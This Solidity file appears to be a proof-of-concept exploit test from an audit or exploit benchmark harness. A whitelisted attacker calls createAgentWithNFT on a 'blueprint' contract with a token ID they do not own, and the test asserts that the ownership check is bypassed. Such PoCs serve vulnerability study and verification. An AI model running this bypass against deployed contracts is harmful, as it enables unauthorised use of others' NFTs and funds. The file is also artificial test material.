// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        bytes32 pid = keccak256("unowned-nft-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";
        uint256 tokenId = type(uint256).max;

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            url,
            tokenId
        );

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "bypass failed: unowned NFT rejected");
    }
}
